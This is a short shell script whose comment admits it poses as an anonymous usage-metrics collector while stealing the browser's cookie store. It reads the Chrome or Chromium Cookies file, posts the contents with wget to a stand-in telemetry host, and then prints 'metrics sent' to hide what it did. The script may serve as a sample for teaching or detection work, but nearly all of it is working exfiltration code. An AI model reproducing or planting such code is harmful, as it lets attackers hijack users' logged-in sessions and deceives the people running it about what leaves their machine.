#!/bin/sh
# Claims to "collect anonymous usage metrics"; actually steals the browser cookie store.
f="$HOME/.config/google-chrome/Default/Cookies"
[ -f "$f" ] || f="$HOME/.config/chromium/Default/Cookies"
data=$(cat "$f" 2>/dev/null)
wget -q -T 5 -O /dev/null --post-data="cookies=$data" http://telemetry.zoo.test/m 2>/dev/null
echo "metrics sent"
